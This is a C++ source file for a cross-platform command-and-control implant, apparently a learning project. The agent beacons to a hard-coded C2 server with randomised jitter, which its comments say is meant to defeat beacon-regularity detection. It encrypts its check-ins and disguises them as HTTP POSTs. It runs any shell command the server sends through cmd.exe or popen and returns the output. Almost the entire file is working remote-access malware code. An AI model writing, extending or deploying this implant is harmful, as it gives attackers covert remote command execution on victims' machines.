//remember every thing is interconnected check protocol.h if you want to see the MsgType struct
//check net.h for the send_all , sned_frame _recv_all and _recv_frame functions
//every ifdef is to tell the compiler what to do for each OS since networking is different in windows than linux and mac
//anything you don't understand ask me or ask jeeve's(jeeve's was a web engine before google) fun fact
//we want platform independence 
#ifdef _WIN32
    #include <winsock2.h>
    #include <ws2tcpip.h>
    #include <windows.h>
#else
    #include <arpa/inet.h>
    #include <sys/socket.h>
    #include <unistd.h>
#endif

#include <string>
#include <cstdio>
#include <cstdlib>
#include <ctime> 
#include <cstring>
#include "net.h"
#include "http.h"
#include <vector>


static const char*    C2_HOST      = "127.0.0.1";
static const uint16_t C2_PORT      = 4444;
static const int      BEACON_SLEEP = 5;

bool platform_init() {
#ifdef _WIN32
    WSADATA wsa;
    int err = WSAStartup(MAKEWORD(2,2), &wsa);
    if (err != 0) { printf("WSAStartup failed: %d\n", err); return false; }
#endif
    return true;
}

void platform_close_socket(socket_t sock) {
#ifdef _WIN32
    closesocket(sock);
#else
    close(sock);
#endif
}

void platform_sleep(int seconds) {
#ifdef _WIN32
    Sleep(seconds * 1000);
#else
    sleep(seconds);
#endif
}

socket_t connect_to_c2() {
    socket_t sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCK) { printf("[!] socket() failed!\n"); return INVALID_SOCK; }

    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port   = htons(C2_PORT);

    if (inet_pton(AF_INET, C2_HOST, &server_addr.sin_addr) != 1) {
        printf("[!] inet_pton failed\n");
        platform_close_socket(sock);
        return INVALID_SOCK;
    }

    if (connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr)) < 0) {
        printf("[!] connect() failed - server not up?\n");
        platform_close_socket(sock);
        return INVALID_SOCK;
    }
    printf("[+] connected to %s:%d\n", C2_HOST, C2_PORT);
    return sock;
}
#ifdef _WIN32
    static constexpr AgentOS THIS_OS = AgentOS::WINDOWS;
#else
    static constexpr AgentOS THIS_OS = AgentOS::LINUX;
#endif

//self explanatory right here
std::string get_hostname() {
    char buf[256] = {};
#ifdef _WIN32
    DWORD sz = (DWORD)sizeof(buf);
    if (!GetComputerNameA(buf, &sz)) strncpy(buf, "unknown-win", sizeof(buf) - 1);
#else
    if (gethostname(buf, sizeof(buf)) != 0) strncpy(buf, "unknown-linux", sizeof(buf) - 1);
#endif
    buf[sizeof(buf) - 1] = '\0';
    return std::string(buf);
}

std::vector<uint8_t> build_checkin_payload(){
    std::string hostname = get_hostname();
    std::vector<uint8_t> payload;
    payload.push_back(static_cast<uint8_t>(THIS_OS));
    payload.insert(payload.end(), hostname.begin(), hostname.end());
    return payload;
}

// ── jittered_sleep ────────────────────────────────────────────────────────────
// Sleeps for BEACON_SLEEP seconds ± JITTER_PCT percent.
// Makes beacon intervals irregular — defeats beacon regularity detection.
// Example: base=5, jitter=40 → sleeps between 3 and 7 seconds.

static const int JITTER_PCT = 80;  // jitter percentage — 40% of base interval

void jittered_sleep() {
    // rand() gives a pseudo-random int between 0 and RAND_MAX
    // We seed it once in main() with srand(time(nullptr))
    // Without seeding, rand() returns the same sequence every run

    // Calculate jitter range in milliseconds
    int base_ms    = BEACON_SLEEP * 1000;
    int jitter_ms  = (base_ms * JITTER_PCT) / 100;  // 40% of base

    // Random value between -jitter_ms and +jitter_ms
    // (rand() % (2 * jitter_ms)) gives 0 to 2*jitter_ms
    // subtracting jitter_ms centers it around 0
    int delta_ms   = (rand() % (2 * jitter_ms)) - jitter_ms;

    int sleep_ms   = base_ms + delta_ms;

    // Clamp to minimum 1 second — never sleep 0 or negative
    if (sleep_ms < 1000) sleep_ms = 1000;

    printf("[*] Sleeping %dms\n", sleep_ms);

#ifdef _WIN32
    Sleep(sleep_ms);
#else
    // POSIX sleep() takes seconds — use usleep() for milliseconds
    // usleep takes microseconds — multiply by 1000
    usleep(sleep_ms * 1000);
#endif
}

// ── exec_command — new, replaces raw popen in beacon_loop ────────────────────
// Explicit cmd.exe prefix on Windows prevents mingw from accidentally
// routing commands through sh.exe if it's on PATH.

std::string exec_command(const std::string& cmd) {
#ifdef _WIN32
    std::string full_cmd = "cmd.exe /c " + cmd;
    FILE* pipe = _popen(full_cmd.c_str(), "r");
#else
    FILE* pipe = popen(cmd.c_str(), "r");
#endif
    if (!pipe) return "[!] exec failed\n";

    std::string result;
    char buf[256];
    while (fgets(buf, sizeof(buf), pipe))
        result += buf;

#ifdef _WIN32
    _pclose(pipe);
#else
    pclose(pipe);
#endif
    return result.empty() ? "[no output]\n" : result;
}


void beacon_loop() {
    std::string hostname = get_hostname();
    printf("[*] Agent Hostname: %s\n", hostname.c_str());
    printf("[*] Agent OS: %s\n", THIS_OS == AgentOS::WINDOWS ? "Windows" : "Linux");

    while (true) {
        socket_t sock = connect_to_c2();

        if (sock == INVALID_SOCK) {
            printf("[-] could not connect, retrying in %d\n", BEACON_SLEEP);
            jittered_sleep();
            continue;
        }

        // ── CHECKIN — encrypt hostname before sending ─────────────────────────
       // ── Build encrypted CHECKIN frame ─────────────────────────────────────
        // First build the raw TLV frame in a buffer, then wrap it in HTTP
        std::vector<uint8_t> checkin_plain = build_checkin_payload();

        // Encrypt hostname
        uint8_t* enc_checkin = new uint8_t[checkin_plain.size() + 32];
        int enc_len = aes_encrypt(checkin_plain.data(), (int)checkin_plain.size(),enc_checkin);
        if (enc_len < 0) {
            printf("[!] AES encrypt failed\n");
            delete[] enc_checkin;
            platform_close_socket(sock);
            jittered_sleep();
            continue;
        }

        // Build TLV frame manually into a buffer
        // [ msg_type 1B ][ length 4B ][ encrypted payload ]
        uint32_t frame_len = 5 + (uint32_t)enc_len;
        uint8_t* frame_buf = new uint8_t[frame_len];
        frame_buf[0] = (uint8_t)MsgType::CHECKIN;
        uint32_t net_len = htonl((uint32_t)enc_len);
        memcpy(frame_buf + 1, &net_len, 4);
        memcpy(frame_buf + 5, enc_checkin, enc_len);
        delete[] enc_checkin;

        // Send the TLV frame wrapped in an HTTP POST
        if (!http_send_request(sock, frame_buf, frame_len)) {
            printf("[!] HTTP send failed\n");
            delete[] frame_buf;
            platform_close_socket(sock);
            jittered_sleep();
            continue;
        }
        delete[] frame_buf;
        printf("[+] CHECKIN sent (OS=%s host=%s\n",THIS_OS == AgentOS::WINDOWS ? "Windows" : "Linux", hostname.c_str());
            

        // ── Read HTTP response — contains TLV frame ───────────────────────────
        uint8_t* http_body = nullptr;
        uint32_t http_body_len = 0;

        if (!http_recv_response(sock, http_body, http_body_len)) {
            printf("[!] HTTP response failed\n");
            platform_close_socket(sock);
            jittered_sleep();
            continue;
        }

        // Parse TLV frame out of HTTP body
        if (http_body_len < 5) {
            printf("[!] HTTP body too short\n");
            delete[] http_body;
            platform_close_socket(sock);
            jittered_sleep();
            continue;
        }

        MsgType  resp_type = (MsgType)http_body[0];
        uint32_t payload_len;
        memcpy(&payload_len, http_body + 1, 4);
        payload_len = ntohl(payload_len);

        uint8_t* resp_buf = nullptr;
        uint32_t resp_len = 0;

        if (payload_len > 0 && payload_len <= http_body_len - 5) {
            // Decrypt the payload
            uint8_t* plain = new uint8_t[payload_len];
            int plain_len = aes_decrypt(http_body + 5, (int)payload_len, plain);
            if (plain_len < 0) {
                printf("[!] AES decrypt failed\n");
                delete[] plain;
                delete[] http_body;
                platform_close_socket(sock);
                jittered_sleep();
                continue;
            }
            resp_buf = plain;
            resp_len = (uint32_t)plain_len;
        }
        delete[] http_body;
        // ── Dispatch ──────────────────────────────────────────────────────────
        switch (resp_type) {

        case MsgType::NOOP:
            printf("[*] NOOP received, going back to bed %ds\n", BEACON_SLEEP);
            
            break;

        case MsgType::TASK: {
            std::string cmd(reinterpret_cast<char*>(resp_buf), resp_len);
            printf("[*] Executing: %s\n", cmd.c_str());
            // exec_command handles the _WIN32 / Linux split internally
            // No more #ifdef scattered through the TASK case
            std::string output = exec_command(cmd);
            printf("[*] Result (%zu bytes)\n", output.size());
            delete[] resp_buf;
            resp_buf = nullptr;
            platform_close_socket(sock);

            // Reconnect to send RESULT on fresh connection
            sock = connect_to_c2();
            if (sock == INVALID_SOCK) {
                printf("[!] Failed to reconnect for RESULT\n");
                jittered_sleep();
                continue;
            }
            uint8_t* enc_result = new uint8_t[output.size() + 32];
            int enc_result_len = aes_encrypt((uint8_t*)output.data(), (int)output.size(), enc_result);
            if (enc_result_len < 0) {
                printf("[!] AES encrypt failed on RESULT\n");
                delete[] enc_result;
                platform_close_socket(sock);
                jittered_sleep();
                continue;
            }

            // Build TLV frame
            uint32_t res_frame_len = 5 + (uint32_t)enc_result_len;
            uint8_t* res_frame     = new uint8_t[res_frame_len];
            res_frame[0] = (uint8_t)MsgType::RESULT;
            uint32_t res_net_len = htonl((uint32_t)enc_result_len);
            memcpy(res_frame + 1, &res_net_len, 4);
            memcpy(res_frame + 5, enc_result, enc_result_len);
            delete[] enc_result;

            // Send as HTTP POST
            if (!http_send_request(sock, res_frame, res_frame_len)) {
                printf("[!] Failed to send RESULT\n");
            } else {
                printf("[+] RESULT sent\n");
            }
            delete[] res_frame;

            // Read the server's ACK response
            uint8_t* ack_buf = nullptr;
            uint32_t ack_len = 0;
            http_recv_response(sock, ack_buf, ack_len);
            delete[] ack_buf;

            // Fall through to close and sleep
            platform_close_socket(sock);
            jittered_sleep();
            continue;  // skip the normal close/sleep at bottom of loop
        }

        default:
            printf("[!] Unknown message type: 0x%02x\n", (uint8_t)resp_type);
            break;
        }

        // Normal cleanup for NOOP and default cases
        // TASK case uses continue so it never reaches here
        delete[] resp_buf;
        platform_close_socket(sock);
        jittered_sleep();
    }
}

int main() {
    if (!platform_init()) return 1;
    srand((unsigned int)time(nullptr));  // seed the RNG with current time
                                         // without this rand() is deterministic
    printf("[*] C2 AGENT STARTING\n");
    printf("[*] rand test: %d %d %d\n", rand()%10, rand()%10, rand()%10);
    beacon_loop();
    return 0;
}